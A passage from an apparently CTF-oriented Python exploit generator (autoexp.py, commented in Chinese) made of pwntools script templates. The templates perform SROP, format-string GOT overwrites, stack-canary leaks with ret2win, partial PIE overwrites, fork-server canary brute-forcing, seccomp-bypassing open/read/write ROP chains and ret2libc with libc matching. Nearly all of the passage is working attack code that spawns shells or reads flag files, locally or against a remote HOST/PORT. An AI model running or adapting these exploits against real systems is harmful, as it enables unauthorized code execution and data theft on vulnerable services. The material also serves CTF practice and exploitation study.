        return ok
    except Exception as e:
        log.failure(f"attempt failed: {{e!r}}")
        try:
            io.close()
        except Exception:
            pass
        return False

def check(keep=False):
    ok = attempt(keep=keep)
    print(f"[{{'OK' if ok else '--'}}] fmt-login")
    return ok

if __name__ == "__main__":
    if HOST:
        io = check(keep=True)
        if not io:
            sys.exit(1)
        io.interactive()
    elif os.environ.get("CHECK"):
        ok = check()
        if ok:
            print("[CHECK-OK]")
        sys.exit(0 if ok else 1)
    else:
        io = check(keep=True)
        if not io:
            log.failure("登录 fmt 失败：检查 NAME/PASS/AGAIN 提示、LEAK_FMT、LIBC")
            sys.exit(1)
        io.interactive()
'''


SROP_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：两次 SROP + 栈迁移（rootersctf 样板） | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 前提：有 pop rax + syscall; 固定可写 DATA; read 能读第二阶段
from pwn import *
import os, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
OFFSET = int(os.environ.get("PADDING", {padding!r}))
POP_RAX = int(os.environ.get("POP_RAX", {pop_rax!r}), 0)
SYSCALL = int(os.environ.get("SYSCALL", {syscall!r}), 0)
DATA = int(os.environ.get("SROP_DATA", {data!r}), 0)
STAGE2_OFF = int(os.environ.get("STAGE2_OFF", {stage2_off!r}), 0)
READ_LEN = int(os.environ.get("READ_LEN", {read_len!r}), 0)
CMD = os.environ.get("CMD", {cmd!r})
SUCCESS = os.environ.get("SUCCESS", {success!r})
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")

def start():
    return remote(HOST, PORT) if HOST else process(BIN)

def attempt(keep=False):
    io = start()
    try:
        f1 = SigreturnFrame()
        f1.rax = constants.SYS_read
        f1.rdi = 0
        f1.rsi = DATA
        f1.rdx = READ_LEN
        f1.rip = SYSCALL
        f1.rbp = DATA + STAGE2_OFF
        f1.rsp = DATA + STAGE2_OFF
        io.send(b"A" * OFFSET + p64(POP_RAX) + p64(15) + bytes(f1))
        sleep(0.15)

        f2 = SigreturnFrame()
        f2.rax = constants.SYS_execve
        f2.rdi = DATA
        f2.rsi = 0
        f2.rdx = 0
        f2.rip = SYSCALL
        f2.rsp = DATA
        payload2 = b"/bin/sh\x00".ljust(STAGE2_OFF, b"\x00")
        # STAGE2_OFF 处首字就是返回地址：f1.rsp 指向这里，ret 后必须落在 POP_RAX
        payload2 += p64(POP_RAX) + p64(15) + bytes(f2)
        io.send(payload2)

        sleep(0.3)
        io.sendline(CMD.encode())
        out = io.recvall(timeout=3)
        ok = (b"uid=" in out or b"__PWNED__" in out
              or (SUCCESS and SUCCESS.encode() in out)
              or bool(re.search(rb"(?:flag|CTF|ctfshow|DASCTF)\{{[A-Za-z0-9_!:-]+\}}", out)))
        if keep and ok:
            return io
        io.close()
        return ok
    except Exception as e:
        log.failure(f"attempt failed: {{e!r}}")
        try:
            io.close()
        except Exception:
            pass
        return False

def check(keep=False):
    ok = attempt(keep=keep)
    print(f"[{{'OK' if ok else '--'}}] srop")
    return ok

if __name__ == "__main__":
    if HOST:
        io = check(keep=True)
        if not io:
            sys.exit(1)
        io.interactive()
    elif os.environ.get("CHECK"):
        ok = check()
        if ok:
            print("[CHECK-OK]")
        sys.exit(0 if ok else 1)
    else:
        io = check(keep=True)
        if not io:
            log.failure("SROP 失败：检查 OFFSET/POP_RAX/SYSCALL/DATA/STAGE2_OFF")
            sys.exit(1)
        io.interactive()
'''


FMTSTR_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：格式化字符串（非 PIE） | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 思路：先用 %p 探参数偏移 -> 用 fmtstr_payload 把某 GOT 改成 system -> 输入 /bin/sh
# 阶段：recon -> offset(格式化参数偏移) -> address(GOT/符号) -> primitive(任意写) -> target
from pwn import *
import os, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
FMT_OFFSET = int(os.environ.get("FMT_OFFSET", "{fmt_offset}"))   # 0 = 自动探测
TARGET_GOT = os.environ.get("TARGET_GOT", "printf")             # 要覆盖的 GOT
TARGET_SYM = os.environ.get("TARGET_SYM", {target_sym!r})       # 写成哪个函数
WRITE_SIZE = os.environ.get("WRITE_SIZE", {write_size!r})       # byte/short/int/long
NUMBWRITTEN = int(os.environ.get("NUMBWRITTEN", {numbwritten!r}))
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")

def start():
    return remote(HOST, PORT) if HOST else process(BIN)

def probe_offset():
    # 输入 marker + %p 序列，找 0x41414141 出现在第几个参数
    io = start()
    io.sendline(b"AAAA" + b".%p" * 20)
    try:
        line = io.recvline(timeout=3)
    except EOFError:
        line = b""
    io.close()
    log.info(f"probe: {{line!r}}")
    parts = line.split(b".")
    for i, part in enumerate(parts):
        if b"41414141" in part:
            return i
    return None

def exploit(off, keep=False):
    io = start()
    if off is None:
        log.failure("没探到格式化参数偏移；程序可能不是 printf(buf) 直出")
        return False
    payload = fmtstr_payload(
        off,
        {{elf.got[TARGET_GOT]: (elf.plt.get(TARGET_SYM) or elf.sym[TARGET_SYM])}},
        write_size=WRITE_SIZE,
        numbwritten=NUMBWRITTEN,
    )
    io.sendline(payload)
    sleep(0.2)
    io.sendline(b"/bin/sh")
    if HOST:
        io.interactive(); return True
    if keep:
        # 校验但不退出 shell：只发 echo/id，拿到标记后把活连接交给 interactive()
        sleep(0.5)
        io.sendline(b"echo __PWNED__; id")
        ok = b"__PWNED__" in io.recvall(timeout=3)
        return io if ok else False
    sleep(0.5)
    io.sendline(b"echo __PWNED__; id; exit")
    return b"__PWNED__" in io.recvall(timeout=3)

if __name__ == "__main__":
    if elf.pie:
        log.warning("PIE：GOT 地址需要基址泄漏，本模板只处理非 PIE")
    off = FMT_OFFSET or probe_offset()
    if os.environ.get("CHECK"):
        ok = exploit(off)
        print(f"[{{'OK' if ok else '--'}}] fmt offset={{off}}")
        if ok:
            print("[CHECK-OK]")
        sys.exit(0 if ok else 1)
    elif HOST:
        exploit(off)
    else:
        io = exploit(off, keep=True)
        if not io:
            log.failure("fmt 失败：检查 FMT_OFFSET / TARGET_GOT / TARGET_SYM")
            sys.exit(1)
        io.interactive()
'''


CANARY_FMT_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：Canary 泄漏（%N$p）+ ret2win | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 思路：先用 %N$p 泄漏 canary（低字节为 0），再 overflow：
#       pad -> canary -> saved rbp -> [ret] -> win
# 前提：存在 printf(buf) 类格式串入口；PADDING 是 buf 到 canary 的距离
from pwn import *
import os, re, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
PADDING = int(os.environ.get("PADDING", {padding!r}))   # buf -> canary
WIN_SYM = {symbol!r}
LEAK_IDX = int(os.environ.get("LEAK_IDX", {leak_idx!r}))  # 0 = 自动试
SUCCESS = os.environ.get("SUCCESS", {success!r})        # 非 shell 题的成功字符串
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")

win = elf.sym[WIN_SYM]
try:
    ret = ROP(elf).find_gadget(["ret"])[0]
except Exception:
    ret = None

def start():
    return remote(HOST, PORT) if HOST else process(BIN)

def leak(idx):
    io = start()
    try:
        io.sendline(f"%{{idx}}$p".encode())
        data = io.recv(timeout=1)
    except Exception:
        io.close(); return None, None
    for tok in re.findall(rb"0x[0-9a-fA-F]+", data or b""):
        v = int(tok, 16)
        if v > 0x100 and (v & 0xff) == 0:   # canary 低字节为 0
            return io, v
    io.close(); return None, None

def build(canary, align):
    payload = b"A" * PADDING + p64(canary) + b"B" * 8
    if ret:
        payload += p64(ret) * align
    payload += p64(win)
    return payload

def attempt(idx, align):
    io, canary = leak(idx)
    if not io:
        return False
    try:
        io.sendline(build(canary, align))
        sleep(0.3)
        io.sendline(b"echo __PWNED__; id; exit")
        out = io.recvall(timeout=2)
        return b"__PWNED__" in out or (SUCCESS and SUCCESS.encode() in out)
    except Exception as e:
        log.debug(f"attempt failed: {{e!r}}")
        return False

def check():
    pref = [13, 39, 40, 41, 42, 43]
    idxs = [LEAK_IDX] if LEAK_IDX else pref + [i for i in range(1, 65) if i not in pref]
    for idx in idxs:
        for a in (0, 1, 2):
            ok = attempt(idx, a)
            print(f"[{{'OK' if ok else '--'}}] leak_idx={{idx}} align={{a}}")
            if ok:
                return idx, a
    return None

if __name__ == "__main__":
    if HOST:
        io, canary = leak(LEAK_IDX or 13)
        assert io, "canary 泄漏失败"
        io.sendline(build(canary, 0))
        io.interactive()
    elif os.environ.get("CHECK"):
        r = check()
        if r is not None:
            print("[CHECK-OK]")
        sys.exit(0 if r is not None else 1)
    else:
        r = check()
        if r is None:
            log.failure("canary 泄漏或 payload 失败：检查 PADDING / LEAK_IDX / SUCCESS")
            sys.exit(1)
        io, canary = leak(r[0])
        io.sendline(build(canary, r[1]))
        io.interactive()
'''


CANARY_SPIE_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：Canary %s 越界读 + PIE 1 字节部分覆写 | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 思路：先多写 1 字节覆盖 canary 的 null，让 %s 带出后 7 字节；
#       再 overflow：pad -> canary -> saved rbp -> 1 字节部分覆写 -> 目标函数
# 前提：程序会把输入当字符串打印（printf("%s", buf) 或 puts(buf) 类）
from pwn import *
import os, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
PADDING = int(os.environ.get("PADDING", {padding!r}))    # buf -> canary
TARGET_BYTE = int(os.environ.get("TARGET_BYTE", {target_byte!r}), 0)
LEAK_PROMPT = os.environ.get("LEAK_PROMPT", {leak_prompt!r}).encode()
ECHO_PROMPT = os.environ.get("ECHO_PROMPT", {echo_prompt!r}).encode()
SUCCESS = os.environ.get("SUCCESS", {success!r})
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")

def start():
    return remote(HOST, PORT) if HOST else process(BIN)

def attempt(byte, tries=8):
    for _ in range(tries):
        io = start()
        try:
            if LEAK_PROMPT:
                io.recvuntil(LEAK_PROMPT, timeout=3)
            io.send(b"A" * (PADDING + 1))          # 覆盖 canary 的 null
            if ECHO_PROMPT:
                io.recvuntil(ECHO_PROMPT, timeout=3)
            data = io.recvuntil(b":\n", timeout=3, drop=True)
            if len(data) < PADDING + 8:
                io.close(); continue
            canary = b"\x00" + data[PADDING + 1:PADDING + 8]
            log.info(f"canary = {{canary.hex()}}")
            # pad -> canary -> saved rbp -> 1 字节部分覆写
            io.send(b"A" * PADDING + canary + b"B" * 8 + p8(byte))
            sleep(0.3)
            io.sendline(b"echo __PWNED__; id; exit")
            out = io.recvall(timeout=2)
            return b"__PWNED__" in out or (SUCCESS and SUCCESS.encode() in out)
        except Exception as e:
            log.debug(f"attempt failed: {{e!r}}")
            try: io.close()
            except Exception: pass
    return False

def check():
    cands = [TARGET_BYTE]
    if os.environ.get("BRUTE_BYTE"):
        cands = list(range(256))
    for b in cands:
        ok = attempt(b)
        print(f"[{{'OK' if ok else '--'}}] target_byte={{b:#x}}")
        if ok:
            return b
    return None

if __name__ == "__main__":
    if not elf.pie:
        log.warning("目标不是 PIE；直接用 --mode canary-fmt 更稳")
    if HOST:
        io = start()
        if LEAK_PROMPT: io.recvuntil(LEAK_PROMPT, timeout=3)
        io.send(b"A" * (PADDING + 1))
        if ECHO_PROMPT: io.recvuntil(ECHO_PROMPT, timeout=3)
        data = io.recvuntil(b":\n", timeout=3, drop=True)
        canary = b"\x00" + data[PADDING + 1:PADDING + 8]
        io.send(b"A" * PADDING + canary + b"B" * 8 + p8(TARGET_BYTE))
        io.interactive()
    elif os.environ.get("CHECK"):
        r = check()
        if r is not None:
            print("[CHECK-OK]")
        sys.exit(0 if r is not None else 1)
    else:
        b = check()
        if b is None:
            log.failure("泄漏或部分覆写失败：试 BRUTE_BYTE=1 或核对 PADDING")
            sys.exit(1)
        io = start()
        if LEAK_PROMPT: io.recvuntil(LEAK_PROMPT, timeout=3)
        io.send(b"A" * (PADDING + 1))
        if ECHO_PROMPT: io.recvuntil(ECHO_PROMPT, timeout=3)
        data = io.recvuntil(b":\n", timeout=3, drop=True)
        canary = b"\x00" + data[PADDING + 1:PADDING + 8]
        io.send(b"A" * PADDING + canary + b"B" * 8 + p8(b))
        io.interactive()
'''


CANARY_GOT_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：改写 __stack_chk_fail@got + 破坏 canary | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 思路：用格式化字符串把 __stack_chk_fail@got 写成目标函数；
#       再把 canary 改坏，函数返回时触发 __stack_chk_fail -> 目标函数
# 前提：printf(buf) 直出；PADDING 是 buf 到 canary 的距离；FMT_IDX 是地址参数位置
from pwn import *
import os, re, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
PADDING = int(os.environ.get("PADDING", {padding!r}))    # buf -> canary
TARGET_SYM = {symbol!r}
GOT_SYM = {got_sym!r}
FMT_IDX = int(os.environ.get("FMT_IDX", {fmt_idx!r}))
CMD = os.environ.get("CMD", {cmd!r})
SUCCESS = os.environ.get("SUCCESS", {success!r})
LOADER = os.environ.get("LOADER", {loader!r})
LIBDIR = os.environ.get("LIBDIR", {libdir!r})
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")

def start():
    if HOST:
        return remote(HOST, PORT)
    if LOADER:
        return process([LOADER, "--library-path", LIBDIR, os.path.abspath(BIN)])
    return process(BIN)

def build(order):
    got = elf.got[GOT_SYM]
    tgt = elf.sym[TARGET_SYM]
    hi, lo = tgt >> 16, tgt & 0xffff
    if order == 0:
        # 先写高 16 位（要求 lo >= hi）
        fmt = p32(got + 2) + p32(got)
        fmt += f"%{{hi - 8}}c%{{FMT_IDX}}$hn".encode()
        fmt += f"%{{lo - hi}}c%{{FMT_IDX + 1}}$hn".encode()
    else:
        # 先写低 16 位（要求 hi >= lo）
        fmt = p32(got) + p32(got + 2)
        fmt += f"%{{lo - 8}}c%{{FMT_IDX}}$hn".encode()
        fmt += f"%{{hi - lo}}c%{{FMT_IDX + 1}}$hn".encode()
    fmt += b"\x00"
    if len(fmt) > PADDING:
        return None
    return fmt + b"A" * (PADDING - len(fmt)) + b"BBBB"

def attempt(order):
    payload = build(order)
    if payload is None:
        return False
    try:
        io = start()
        io.send(payload)
        sleep(0.3)
        try:
            io.sendline(CMD.encode())
        except Exception:
            pass
        out = io.recvall(timeout=3)
        return (b"__PWNED__" in out or b"uid=" in out
                or bool(re.search(rb"(?:flag|CTF|ctfshow|DASCTF)\{{[A-Za-z0-9_!:-]+\}}", out))
                or (SUCCESS and SUCCESS.encode() in out))
    except Exception as e:
        log.debug(f"attempt failed: {{e!r}}")
        return False

def check():
    # order 0 要求 lo >= hi（先写高 16 位），order 1 要求 hi >= lo；
    # 不满足时 % 负数 c 会被当成标志位，写错值还不报错
    tgt = elf.sym[TARGET_SYM]
    hi, lo = tgt >> 16, tgt & 0xffff
    orders = [o for o in (0, 1) if (o == 0 and lo >= hi) or (o == 1 and hi >= lo)]
    for order in orders:
        ok = attempt(order)
        print(f"[{{'OK' if ok else '--'}}] order={{order}}")
        if ok:
            return order
    return None

if __name__ == "__main__":
    if HOST:
        tgt = elf.sym[TARGET_SYM]
        hi, lo = tgt >> 16, tgt & 0xffff
        order = 0 if lo >= hi else 1
        p = build(order)
        if p is None:
            log.failure("GOT 覆写 payload 超出 PADDING")
            sys.exit(1)
        io = start(); io.send(p); io.interactive()
    elif os.environ.get("CHECK"):
        r = check()
        if r is not None:
            print("[CHECK-OK]")
        sys.exit(0 if r is not None else 1)
    else:
        order = check()
        if order is None:
            log.failure("GOT 覆写失败：检查 PADDING / FMT_IDX / GOT_SYM")
            sys.exit(1)
        io = start(); io.send(build(order)); io.interactive()
'''

FORK_CANARY_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：fork 服务 Canary 泄漏 + ret2win | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 思路：多写 1 字节覆盖 canary 的 null，puts/%s 带出剩余 canary 字节；
#       父进程 fork 出的下一个子进程 canary 相同，再 overflow 到目标函数
# 注意：banner 会被子进程重复 flush，必须累积输出后全局搜索
from pwn import *
import os, sys, time

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
PADDING = int(os.environ.get("PADDING", {padding!r}))       # buf -> canary
LEAK_PAD = int(os.environ.get("LEAK_PAD", PADDING + 1))
CANARY_BYTES = int(os.environ.get("CANARY_BYTES", {canary_bytes!r}))
JUNK_WORDS = int(os.environ.get("JUNK_WORDS", {junk_words!r}))
TARGET_SYM = {symbol!r}
SUCCESS = os.environ.get("SUCCESS", {success!r})
LOADER = os.environ.get("LOADER", {loader!r})
LIBDIR = os.environ.get("LIBDIR", {libdir!r})
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")

def start():
    if HOST:
        return remote(HOST, PORT)
    if LOADER:
        return process([LOADER, "--library-path", LIBDIR, os.path.abspath(BIN)])
    return process(BIN)

def drain(io, seconds=0.5):
    end = time.time() + seconds
    while time.time() < end:
        try:
            d = io.recv(timeout=0.2)
            if not d:
                break
        except EOFError:
            break

def attempt():
    try:
        io = start()
        time.sleep(0.5)
        drain(io, 0.5)
        io.send(b"A" * LEAK_PAD)
        buf = b""
        end = time.time() + 3
        while time.time() < end:
            try:
                d = io.recv(timeout=0.3)
                if not d:
                    break
                buf += d
            except EOFError:
                break
        idx = buf.find(b"A" * LEAK_PAD)
        if idx < 0:
            io.close(); return False
        canary = b"\x00" + buf[idx + LEAK_PAD: idx + LEAK_PAD + CANARY_BYTES]
        log.info(f"canary = {{canary.hex()}}")
        time.sleep(0.5)
        drain(io, 0.5)
        junk = (p32 if elf.bits == 32 else p64)(0x42424242) * JUNK_WORDS
        payload = b"A" * PADDING + canary + junk + p64(elf.sym[TARGET_SYM]) \
            if elf.bits == 64 else b"A" * PADDING + canary + junk + p32(elf.sym[TARGET_SYM])
        io.send(payload)
        time.sleep(0.5)
        io.sendline(b"echo __PWNED__; id; exit")
        out = io.recvall(timeout=3)
        return b"__PWNED__" in out or (SUCCESS and SUCCESS.encode() in out)
    except Exception as e:
        log.debug(f"attempt failed: {{e!r}}")
        return False

def check():
    ok = attempt()
    print(f"[{{'OK' if ok else '--'}}] fork-canary")
    return ok

if __name__ == "__main__":
    if HOST:
        io = start()
        drain(io, 0.5); io.send(b"A" * LEAK_PAD)
        buf = b""
        end = time.time() + 3
        while time.time() < end:
            try: buf += io.recv(timeout=0.3)
            except EOFError: break
        idx = buf.find(b"A" * LEAK_PAD)
        canary = b"\x00" + buf[idx + LEAK_PAD: idx + LEAK_PAD + CANARY_BYTES]
        drain(io, 0.5)
        junk = (p32 if elf.bits == 32 else p64)(0x42424242) * JUNK_WORDS
        io.send(b"A" * PADDING + canary + junk + ((p32 if elf.bits == 32 else p64)(elf.sym[TARGET_SYM])))
        io.interactive()
    elif os.environ.get("CHECK"):
        ok = check()
        if ok:
            print("[CHECK-OK]")
        sys.exit(0 if ok else 1)
    elif not check():
        log.failure("fork canary 失败：检查 PADDING / LEAK_PAD / JUNK_WORDS")
        sys.exit(1)
'''


ORW64_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：seccomp ORW（64 位 ROP） | 架构：amd64
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 思路：seccomp 禁了 execve，改用 open/read/write 三个 syscall 读 flag
# 链：read(0,bss,0x100) -> open(bss,0) -> read(3,bss,0x100) -> write(1,bss,0x100)
# 前提：ELF 里能找到 pop rax/rdi/rsi/rdx; ret 和 syscall  gadget
from pwn import *
import os, re, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
PADDING = int(os.environ.get("PADDING", {padding!r}))
BSS = int(os.environ.get("BSS", {bss!r}), 0)
ORW_PATH = os.environ.get("ORW_PATH", {orw_path!r}).encode()
MAX_INPUT = int(os.environ.get("MAX_INPUT", {max_input!r}))
SUCCESS = os.environ.get("SUCCESS", {success!r})
LOADER = os.environ.get("LOADER", {loader!r})
LIBDIR = os.environ.get("LIBDIR", {libdir!r})
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")

def gadget(seq):
    try:
        return ROP(elf).find_gadget(seq)[0]
    except Exception:
        return None

POP_RAX = gadget(["pop rax", "ret"])
POP_RDI = gadget(["pop rdi", "ret"])
POP_RSI = gadget(["pop rsi", "ret"])
POP_RDX = gadget(["pop rdx", "ret"])
SYSCALL = gadget(["syscall", "ret"]) or gadget(["syscall"])
missing = [n for n, v in (("pop rax", POP_RAX), ("pop rdi", POP_RDI),
                          ("pop rsi", POP_RSI), ("pop rdx", POP_RDX),
                          ("syscall", SYSCALL)) if not v]
if missing:
    log.failure(f"缺少 gadget: {{missing}}")
    sys.exit(1)
PIE_BASE = int(os.environ.get("PIE_BASE", {pie_base!r}))
if elf.pie:
    if not PIE_BASE:
        log.failure("PIE 需要 PIE_BASE")
        sys.exit(1)
    POP_RAX += PIE_BASE; POP_RDI += PIE_BASE
    POP_RSI += PIE_BASE; POP_RDX += PIE_BASE; SYSCALL += PIE_BASE
    BSS += PIE_BASE

def start():
    if HOST:
        return remote(HOST, PORT)
    if LOADER:
        return process([LOADER, "--library-path", LIBDIR, os.path.abspath(BIN)])
    return process(BIN)

def build():
    # syscall 号：0=read, 2=open, 1=write；fd 3 是 open 的返回值
    chain = [
        POP_RAX, 0, POP_RDI, 0, POP_RSI, BSS, POP_RDX, 0x100, SYSCALL,
        POP_RAX, 2, POP_RDI, BSS, POP_RSI, 0, POP_RDX, 0, SYSCALL,
        POP_RAX, 0, POP_RDI, 3, POP_RSI, BSS, POP_RDX, 0x100, SYSCALL,
        POP_RAX, 1, POP_RDI, 1, POP_RSI, BSS, POP_RDX, 0x100, SYSCALL,
    ]
    return flat({{PADDING: chain}})

def attempt():
    payload = build()
    if MAX_INPUT and len(payload) > MAX_INPUT:
        log.failure(f"payload {{len(payload)}} > 输入上限 {{MAX_INPUT}}，需要 staging（未实现）")
        return False
    try:
        io = start()
        io.send(payload)
        sleep(0.2)
        io.send(ORW_PATH + b"\x00")     # 供链里第一个 read 写入 bss
        out = io.recvall(timeout=3)
        return bool(re.search(rb"(?:flag|CTF|ctfshow|DASCTF)\{{[A-Za-z0-9_!:-]+\}}", out)) or (SUCCESS and SUCCESS.encode() in out)
    except Exception as e:
        log.debug(f"attempt failed: {{e!r}}")
        return False

if __name__ == "__main__":
    if HOST:
        io = start(); io.send(build()); sleep(0.2)
        io.send(ORW_PATH + b"\x00"); io.interactive()
    elif os.environ.get("CHECK"):
        ok = attempt()
        print(f"[{{'OK' if ok else '--'}}] seccomp-orw")
        if ok:
            print("[CHECK-OK]")
        sys.exit(0 if ok else 1)
    elif not attempt():
        log.failure("ORW 失败：确认 BSS / ORW_PATH / syscall gadget")
        sys.exit(1)
'''


LIBC_FIXED = [
    "/lib/x86_64-linux-gnu/libc.so.6",
    "/usr/lib/x86_64-linux-gnu/libc.so.6",
    "/mnt/work-host/题型/libc/2.23/i386/libc.so.6",
    "/mnt/work-host/题型/libc/2.27/i386/libc-2.27.so",
    "/mnt/work-host/题型/libc/2.27/amd64/libc.so.6",
    "/mnt/work-host/题型/libc/2.31/amd64/libc.so.6",
    "/mnt/work-host/题型/libc/2.35/amd64/libc.so.6",
]


def find_libcs(elf, binary=None):
    """扫描本地已有 libc；优先级：题目同目录 > 系统 libc > 题库。

    不扫 实习计划学习 这类超大目录（9p 上会慢到分钟级）。
    """
    out, seen = [], set()

    def add(p):
        try:
            if os.path.getsize(p) > 6_000_000:
                return
            lib = ELF(p, checksec=False)
            if lib.arch != elf.arch or lib.bits != elf.bits:
                return
            if "puts" not in lib.symbols or "system" not in lib.symbols:
                return
            binsh = next(lib.search(b"/bin/sh"), None)
            key = (lib.sym["puts"], lib.sym["system"], binsh)
            if key in seen:
                return
            seen.add(key)
            out.append(os.path.abspath(p))
        except Exception:
            pass

    if binary:
        d = os.path.dirname(os.path.abspath(binary))
        if os.path.isdir(d):
            for f in os.listdir(d):
                if f.startswith("libc") and ".so" in f:
                    add(os.path.join(d, f))

    for p in LIBC_FIXED:
        if os.path.exists(p):
            add(p)
    return out


RET2LIBC_AUTO_TEMPLATE = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 题目：{title} | 类型：ret2libc（自动匹配本地 libc） | 架构：{arch}
# 生成：autoexp.py（本地 CHECK 通过后再标 PASS）
# 思路：泄漏 puts@got，用“低 12 位 + 页对齐”匹配本地 libc，再打 system
# 注意：匹配用的是本地已有 libc 文件；远程 libc 不同时需要手工换库
from pwn import *
import itertools
import os, sys

# ================= 可改参数 =================
BIN = os.path.abspath(os.environ.get("BIN", sys.argv[1] if len(sys.argv) > 1 else {binary_rel!r}))
LIBC_PATHS = {libc_paths!r}
OFFSET = int(os.environ.get("PADDING", {padding!r}))
MAIN = {main!r}
ALIGN = int(os.environ.get("ALIGN", {align!r}))
HOST = os.environ.get("HOST", "")
PORT = int(os.environ.get("PORT", "0"))
# ============================================

context.binary = elf = ELF(BIN, checksec=False)
context.arch = elf.arch
context.log_level = os.environ.get("LOG", "debug")

rop = ROP(elf)
def _g(seq):
    r = rop.find_gadget(seq)
    return r[0] if r else None
POP_RDI = _g(["pop rdi", "ret"])
RET = _g(["ret"])
if POP_RDI is None:
    log.failure("ret2libc: 二进制内没有 pop rdi; ret；stage1 的 puts(puts@got) 依赖它，"
                "此时还没有 libc 基址，不能改用 libc gadget。请改 --mode ret2csu/srop 或手工")
    sys.exit(2)
if RET is None:
    log.failure("ret2libc: 二进制内没有 ret gadget，无法做栈对齐")
    sys.exit(2)

PRE_WAIT = {pre_wait!r}
PRE_SEND = {pre_send!r}

def _b(x):
    return x.encode().decode("unicode_escape").encode("latin1")

def prelude(io):
    for w, s in zip_longest(PRE_WAIT, PRE_SEND, fillvalue=""):
        if w:
            io.recvuntil(_b(w), timeout=5)
        if s:
            io.send(_b(s))
PUTS_PLT = elf.plt["puts"]
PUTS_GOT = elf.got["puts"]

def start():
    return remote(HOST, PORT) if HOST else process(BIN)

def leak_stage(align):
    chain = [POP_RDI, PUTS_GOT, PUTS_PLT, elf.sym[MAIN]]
    return flat({{OFFSET: [RET] * align + chain}})

def read_leak(io, puts_off):
    want = 6 if elf.bits == 64 else 4
    for _ in range(30):
        try:
            line = io.recvline(timeout=2)
        except EOFError:
            return None
        if not line:
            return None
        data = line.rstrip(b"\r\n")
        if len(data) >= want:
            data = data[-want:]
            v = u64(data.ljust(8, b"\x00")) if elf.bits == 64 else u32(data)
            if v > 0x10000 and ((v - puts_off) & 0xfff) == 0:
                return v
    return None

def attempt(align, path):
    try:
        libc = ELF(path, checksec=False)
        off = libc.sym.get("puts")
        if not off:
            return False
        io = start()
        prelude(io)
        io.sendline(leak_stage(align))
        leak = read_leak(io, off)
        if not leak:
            return False
        base = leak - off
        if (base & 0xfff) or ((off & 0xfff) != (leak & 0xfff)):
            return False
        libc.address = base
        log.info(f"libc {{path}} base {{hex(base)}}")
        binsh = next(libc.search(b"/bin/sh"))
        io.sendline(flat({{OFFSET: [RET] * (1 - (align & 1))
                                 + [POP_RDI, binsh, libc.sym["system"]]}}))
        sleep(0.5)
        io.sendline(b"echo __PWNED__; id; exit")
        return b"__PWNED__" in io.recvall(timeout=3)
    except Exception as e:
        log.debug(f"attempt failed: {{e!r}}")
        return False

def check():
    for a in (0, 1, 2):
        for p in LIBC_PATHS:
            ok = attempt(a, p)
            print(f"[{{'OK' if ok else '--'}}] align={{a}} libc={{p}}")
            if ok:
                return a, p
    return None

if __name__ == "__main__":
    if elf.pie:
        log.warning("PIE：elf 基址仍需额外泄漏")
    if HOST:
        ok = check()
        assert ok, "没有匹配到 libc"
        libc = ELF(ok[1], checksec=False)
        io = start(); prelude(io); io.sendline(leak_stage(ok[0]))
        leak = read_leak(io, libc.sym["puts"])
        if leak is None:
